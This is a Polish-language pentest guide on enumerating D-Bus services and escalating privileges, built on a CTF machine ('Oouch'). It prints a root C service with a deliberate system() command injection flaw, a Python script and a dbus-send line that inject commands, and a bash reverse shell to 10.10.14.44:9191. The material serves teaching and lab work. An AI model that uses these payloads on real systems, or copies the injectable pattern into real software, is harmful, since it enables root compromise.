# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>Eskalacja uprawnień przez enumerację D-Bus i wstrzyknięcie poleceń

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**Enumeracja w GUI**

D-Bus pełni rolę pośrednika komunikacji międzyprocesowej (IPC) w środowiskach graficznych Ubuntu. W Ubuntu działa jednocześnie kilka magistral komunikatów: magistrala systemowa, używana głównie przez **usługi z podwyższonymi uprawnieniami do udostępniania usług istotnych dla całego systemu**, oraz magistrala sesji dla każdego zalogowanego użytkownika, udostępniająca usługi istotne wyłącznie dla danego użytkownika. Skupiamy się przede wszystkim na magistrali systemowej, ponieważ jest powiązana z usługami działającymi z wyższymi uprawnieniami (np. roota), a naszym celem jest eskalacja uprawnień. Warto zauważyć, że architektura D-Bus wykorzystuje „router” dla każdej magistrali sesji. Odpowiada on za przekierowywanie komunikatów klientów do odpowiednich usług na podstawie adresu określonego przez klientów dla usługi, z którą chcą się komunikować.<sup>[[1]](#references)</sup>

Usługi w D-Bus są definiowane przez udostępniane przez nie **obiekty** i **interfejsy** . Obiekty można porównać do instancji klas w standardowych językach obiektowych (OOP); każda instancja jest jednoznacznie identyfikowana przez **ścieżkę obiektu**. Ta ścieżka, podobnie jak ścieżka systemu plików, jednoznacznie identyfikuje każdy obiekt udostępniany przez usługę. Kluczowym interfejsem w kontekście badań jest interfejs **org.freedesktop.DBus.Introspectable** , który zawiera jedną metodę: Introspect. Metoda ta zwraca reprezentację XML obsługiwanych przez obiekt metod, sygnałów i właściwości; tutaj skupiamy się na metodach, pomijając właściwości i sygnały.

Do komunikacji z interfejsem D-Bus użyto dwóch narzędzi: narzędzia CLI o nazwie **gdbus** , które ułatwia wywoływanie w skryptach metod udostępnianych przez D-Bus, oraz [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), narzędzia graficznego opartego na Pythonie, przeznaczonego do enumerowania usług dostępnych na każdej magistrali i wyświetlania obiektów zawartych w każdej usłudze.

```bash
sudo apt-get install d-feet
```

Jeśli sprawdzasz **magistralę sesji**, najpierw potwierdź jej bieżący adres:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

Na pierwszym obrazie przedstawiono usługi zarejestrowane na magistrali systemowej D-Bus; po wybraniu przycisku System Bus wyróżniono usługę **org.debin.apt** . D-Feet odpytuje tę usługę o obiekty, a następnie wyświetla interfejsy, metody, właściwości i sygnały wybranych obiektów, co pokazano na drugim obrazie. Podano również sygnaturę każdej metody.

Istotną funkcją jest wyświetlanie **identyfikatora procesu (pid)** usługi oraz jej **wiersza poleceń**, co przydaje się do sprawdzenia, czy usługa działa z podwyższonymi uprawnieniami — istotne z punktu widzenia badań.

**D-Feet umożliwia również wywoływanie metod**: użytkownicy mogą wprowadzać wyrażenia Pythona jako parametry, które D-Feet konwertuje na typy D-Bus przed przekazaniem ich usłudze.

Należy jednak pamiętać, że **niektóre metody wymagają uwierzytelnienia** , zanim będzie można je wywołać. Pominiemy te metody, ponieważ naszym celem jest eskalacja uprawnień bez poświadczeń.

Warto również pamiętać, że niektóre usługi pytają inną usługę D-Bus o nazwie org.freedeskto.PolicyKit1, czy użytkownik powinien mieć możliwość wykonania określonych działań.

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**Enumeracja z wiersza poleceń**

### <span class="translation-source-anchor" id="list-service-objects"></span>Wyświetlanie obiektów usługi

Otwarte interfejsy D-Bus można wyświetlić za pomocą:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

Usługi oznaczone jako **`(activatable)`** są szczególnie interesujące, ponieważ **jeszcze nie działają**, ale żądanie wysłane do magistrali może je uruchomić na żądanie. Nie poprzestawaj na `busctl list`; ustal, jakie rzeczywiste pliki binarne są przypisane do tych nazw.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

Dzięki temu szybko ustalisz, która ścieżka `Exec=` zostanie uruchomiona dla aktywowalnej nazwy i z jaką tożsamością. Jeśli plik binarny lub łańcuch jego uruchamiania jest słabo zabezpieczony, nieaktywna usługa nadal może stanowić ścieżkę eskalacji uprawnień.

W przypadku uprzywilejowanej usługi do obrazowania USB powiąż jej nazwę w magistrali systemowej z **obowiązującą** polityką dotyczącą zapisu obrazu. Starsza reguła dostawcy może przyznawać administracyjnej grupie uniksowej `ResultActive=yes` bez wyświetlania monitu o hasło; potwierdź, że bieżące konto należy do tej grupy, sesja jest aktywna, reguła jest rzeczywiście załadowana i nie została nadpisana, a zainstalowane narzędzie pomocnicze nadal akceptuje wskazane przez wywołującego ścieżki źródłowe i docelowe. Sam opis usługi ani stara wersja pakietu nie dowodzą, że możliwy jest dostęp do dowolnych plików. Brak deskryptora aktywacji nie wyklucza też, że usługa już działa. Sprawdź stałe pliki polityk i usług bez wywoływania metody zapisu obrazu; zobacz [oryginalną analizę usługi](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/).

#### <span class="translation-source-anchor" id="connections"></span>Połączenia

[Z Wikipedii:](https://en.wikipedia.org/wiki/D-Bus) Gdy proces nawiązuje połączenie z magistralą, magistrala przypisuje mu specjalną nazwę, zwaną _unikatową nazwą połączenia_. Nazwy magistrali tego typu są niezmienne — gwarantuje się, że nie ulegną zmianie, dopóki istnieje połączenie — a co ważniejsze, nie można ich ponownie wykorzystać w trakcie działania magistrali. Oznacza to, że żadne inne połączenie z tą magistralą nigdy nie otrzyma takiej unikatowej nazwy połączenia, nawet jeśli ten sam proces zamknie połączenie z magistralą i utworzy nowe. Unikatowe nazwy połączeń łatwo rozpoznać, ponieważ zaczynają się od znaku dwukropka, który w innych przypadkach jest niedozwolony.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>Informacje o obiekcie usługi

Następnie możesz uzyskać informacje o interfejsie za pomocą:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

Powiąż też nazwę magistrali z jednostką `systemd` i ścieżką do pliku wykonywalnego:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

To odpowiada na istotne podczas eskalacji uprawnień pytanie operacyjne: **jeśli wywołanie metody się powiedzie, który rzeczywisty plik binarny i która jednostka wykonają działanie?**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>Wyświetlanie interfejsów obiektu usługi

Musisz mieć odpowiednie uprawnienia.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>Introspekcja interfejsu obiektu usługi

Zwróć uwagę, że w tym przykładzie wybrano najnowszy znaleziony interfejs za pomocą parametru `tree` (_zobacz poprzednią sekcję_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

Zwróć uwagę na metodę `.Block` interfejsu `htb.oouch.Block` (tę, która nas interesuje). Litera „s” w pozostałych kolumnach może oznaczać, że metoda oczekuje ciągu znaków.

Zanim spróbujesz czegoś niebezpiecznego, najpierw sprawdź metodę **nastawioną na odczyt** lub inną metodę o niskim ryzyku. Pozwoli to jasno rozróżnić trzy przypadki: nieprawidłową składnię, dostęp do metody z odmową uprawnień albo dostęp do metody i przyznane uprawnienia.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>Powiązywanie metod D-Bus z politykami i działaniami

Introspekcja informuje, **co** możesz wywołać, ale nie wyjaśnia, **dlaczego** dane wywołanie jest dozwolone lub odrzucane. Do praktycznej analizy eskalacji uprawnień zwykle trzeba sprawdzić jednocześnie **trzy warstwy**:

1. **Metadane aktywacji** (pliki `.service` lub `SystemdService=`), aby ustalić, który plik binarny i jednostka zostaną faktycznie uruchomione.
2. **Zasady D-Bus w formacie XML** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`), aby ustalić, kto może `own`, `send_destination` lub `receive_sender`.
3. **Pliki akcji Polkit** (`/usr/share/polkit-1/actions/*.policy`), aby poznać domyślny model autoryzacji (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`).

Przydatne polecenia:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

**Nie** zakładaj mapowania 1:1 między metodą D-Bus a akcją Polkit. Ta sama metoda może wybierać inną akcję w zależności od modyfikowanego obiektu lub kontekstu działania. Dlatego praktyczny sposób postępowania wygląda tak:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` oraz wyszukiwanie odpowiednich plików `.policy`
3. niskiego ryzyka sondy działającego systemu za pomocą `busctl call`, `gdbus call` lub `dbusmap --enable-probes --null-agent`

Usługi pośredniczące lub zapewniające zgodność wymagają szczególnej uwagi. **Usługa pośrednicząca działająca jako root** , która przekazuje żądania do innej usługi D-Bus za pośrednictwem własnego, wcześniej ustanowionego połączenia, może nieumyślnie sprawić, że usługa zaplecza będzie traktować każde żądanie jako pochodzące od UID 0, o ile tożsamość pierwotnego wywołującego nie zostanie ponownie zweryfikowana.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>Interfejs monitorowania/przechwytywania

Mając wystarczające uprawnienia (same uprawnienia `send_destination` i `receive_sender` nie wystarczą), możesz **monitorować komunikację D-Bus**.

Aby **monitorować** **komunikację** , musisz być **rootem.** Jeśli mimo uprawnień roota nadal napotykasz problemy, sprawdź [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) oraz [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> Jeśli wiesz, jak skonfigurować plik konfiguracyjny D-Bus, aby **umożliwić użytkownikom innym niż root podsłuchiwanie** komunikacji, proszę **skontaktuj się ze mną**!

Różne sposoby monitorowania:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

W poniższym przykładzie monitorowany jest interfejs `htb.oouch.Block`, a **wiadomość „**_**lalalalal**_**” jest wysyłana przez miscommunication**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

Zamiast `monitor` możesz użyć `capture`, aby zapisać wyniki w pliku **pcapng** , który można otworzyć w Wiresharku:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>Filtrowanie całego szumu <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

Jeśli na magistrali jest po prostu zbyt dużo informacji, przekaż regułę dopasowania, na przykład taką:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

Można podać wiele reguł. Wiadomość zostanie wyświetlona, jeśli będzie pasować do _którejkolwiek_ z nich. Na przykład:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

Więcej informacji o składni reguł dopasowania znajdziesz w [dokumentacji D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html).<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>Więcej

`busctl` ma jeszcze więcej opcji — [**znajdziesz je wszystkie tutaj**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**Podatny scenariusz**

Jako użytkownik **qtc wewnątrz hosta „oouch” z HTB** możesz znaleźć **nieoczekiwany plik konfiguracyjny D-Bus** znajdujący się w _/etc/dbus-1/system.d/htb.oouch.Block.conf_:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

Z poprzedniej konfiguracji wynika, że **aby wysyłać i odbierać informacje** za pośrednictwem tej komunikacji D-BUS, musisz być użytkownikiem `root` lub `www-data`.

Jako użytkownik **qtc** wewnątrz kontenera Docker **aeb4525789d8** możesz znaleźć kod związany z D-Bus w pliku _/code/oouch/routes.py._ Oto interesujący fragment kodu:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

Jak widać, **nawiązuje on połączenie z interfejsem D-Bus** i przekazuje adres „client_ip” do **funkcji „Block”** .

Po drugiej stronie połączenia D-Bus działa skompilowany plik binarny napisany w C. Ten kod **nasłuchuje** w połączeniu D-Bus **na adres IP i wywołuje iptables za pomocą funkcji `system`** , aby zablokować podany adres IP.\
**Wywołanie funkcji `system` jest celowo podatne na wstrzyknięcie polecenia**, więc taki ładunek utworzy powłokę zwrotną: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>Wykorzystaj lukę

Na końcu tej strony znajdziesz **pełny kod aplikacji D-Bus w języku C**. W jego treści, w wierszach 91–97, można znaleźć informacje o tym, jak **ścieżka obiektu `D-Bus object path`** oraz **nazwa `interface name`** są **rejestrowane**. Informacje te będą potrzebne do wysłania danych przez połączenie D-Bus:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

Ponadto w wierszu 57 można znaleźć informację, że **jedyna zarejestrowana metoda** tej komunikacji D-Bus nazywa się `Block`(_**Dlatego w następnej sekcji ładunki zostaną wysłane do obiektu usługi `htb.oouch.Block`, interfejsu `/htb/oouch/Block` oraz metody `Block`**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

Poniższy kod w Pythonie wyśle ładunek przez połączenie D-Bus do metody `Block` za pomocą `block_iface.Block(runme)` (_zwróć uwagę, że kod został wyodrębniony z poprzedniego fragmentu_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl i dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` to narzędzie służące do wysyłania wiadomości do „magistrali komunikatów”.
- Magistrala komunikatów – oprogramowanie używane przez systemy do ułatwiania komunikacji między aplikacjami. Jest powiązana z kolejką komunikatów (wiadomości są uporządkowane w kolejności), ale w magistrali komunikatów są one wysyłane w modelu subskrypcji, a także bardzo szybko.
- Znacznik „-system” służy do wskazania, że jest to komunikat systemowy, a nie komunikat sesji (domyślnie).
- Znacznik „–print-reply” służy do odpowiedniego wyświetlenia naszej wiadomości oraz odebrania odpowiedzi w czytelnym dla człowieka formacie.
- „–dest=Dbus-Interface-Block” to adres interfejsu D-Bus.
- „–string:” określa typ wiadomości, którą chcemy wysłać do interfejsu. Wiadomości można wysyłać w różnych formatach, takich jak double, bytes, booleans, int czy objpath. Spośród nich „ścieżka obiektu” jest przydatna, gdy chcemy przekazać ścieżkę pliku do interfejsu D-Bus. W tym przypadku możemy użyć specjalnego pliku (FIFO), aby przekazać polecenie do interfejsu w postaci nazwy pliku. „string:;” – służy do ponownego wywołania ścieżki obiektu, w której umieszczamy plik/polecenie powłoki zwrotnej FIFO.

_Zwróć uwagę, że w `htb.oouch.Block.Block` pierwsza część (`htb.oouch.Block`) wskazuje obiekt usługi, a ostatnia część (`.Block`) wskazuje nazwę metody._

### <span class="translation-source-anchor" id="c-code"></span>Kod C

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>Zautomatyzowane narzędzia pomocnicze do enumeracji (2023–2025)

Ręczna enumeracja dużej powierzchni ataku D-Bus za pomocą `busctl`/`gdbus` szybko staje się uciążliwa. Dwa niewielkie, wolne i otwarte narzędzia udostępnione w ciągu ostatnich kilku lat mogą przyspieszyć pracę podczas testów red team lub rozgrywek CTF:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap („Nmap dla D-Bus”)
* Autor: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* Napisane w C; pojedynczy statyczny plik binarny (<50 kB), który odwiedza każdą ścieżkę obiektu, pobiera XML z `Introspect` i przypisuje go do PID/UID właściciela.<sup>[[5]](#references)</sup>
* Przydatne flagi:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* Narzędzie oznacza niezabezpieczone nazwy dobrze znane znakiem `!`, natychmiast ujawniając usługi, które można *przejąć* , lub wywołania metod dostępne z nieuprzywilejowanej powłoki.

### uptux.py
* Autor: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* Skrypt napisany wyłącznie w Pythonie, który wyszukuje *zapisywalne* ścieżki w jednostkach systemd **oraz** pliki zasad D-Bus z nadmiernie liberalnymi uprawnieniami (np. `send_destination="*"`).<sup>[[6]](#references)</sup>
* Szybki sposób użycia:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* Moduł D-Bus przeszukuje poniższe katalogi i wskazuje każdą usługę, którą zwykły użytkownik może podszyć lub przejąć:
  * `/etc/dbus-1/system.d/` oraz `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (nadpisania dostawcy)

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>Znaczące błędy związane z eskalacją uprawnień w D-Bus (2024–2025)

Śledzenie niedawno opublikowanych CVE pomaga wykrywać podobne niebezpieczne wzorce we własnym kodzie. Dwa dobre, niedawne przykłady to:<sup>[[2]](#references)[[3]](#references)</sup>

| Rok | CVE | Komponent | Przyczyna źródłowa | Wniosek z perspektywy ofensywnej |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | Usługa działająca jako root udostępniała interfejs D-Bus, który użytkownicy bez uprawnień mogli rekonfigurować, w tym ładować zachowanie makr kontrolowane przez atakującego. | Jeśli demon udostępnia w magistrali systemowej **zarządzanie urządzeniami/profilami/konfiguracją** , traktuj zapisywalną konfigurację i funkcje makr jako prymitywy umożliwiające wykonanie kodu, a nie tylko „ustawienia”. |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | Proxy zgodności działające jako root przekazywało żądania do usług zaplecza, nie zachowując kontekstu bezpieczeństwa pierwotnego wywołującego, przez co usługi zaplecza ufały proxy jako użytkownikowi UID 0. | Traktuj usługi D-Bus typu **proxy / most / warstwa zgodności** jako odrębną klasę błędów: jeśli przekazują uprzywilejowane wywołania, sprawdź, jak UID wywołującego i kontekst Polkit są przekazywane do zaplecza. |

Wzorce, na które warto zwrócić uwagę:
1. Usługa działa **jako root w magistrali systemowej**.
2. Albo **brak kontroli autoryzacji**, albo kontrola jest wykonywana względem **niewłaściwego podmiotu**.
3. Dostępna metoda ostatecznie zmienia stan systemu: instaluje pakiety, zmienia użytkowników/grupy, modyfikuje konfigurację programu rozruchowego, aktualizuje profile urządzeń, zapisuje pliki lub bezpośrednio wykonuje polecenia.

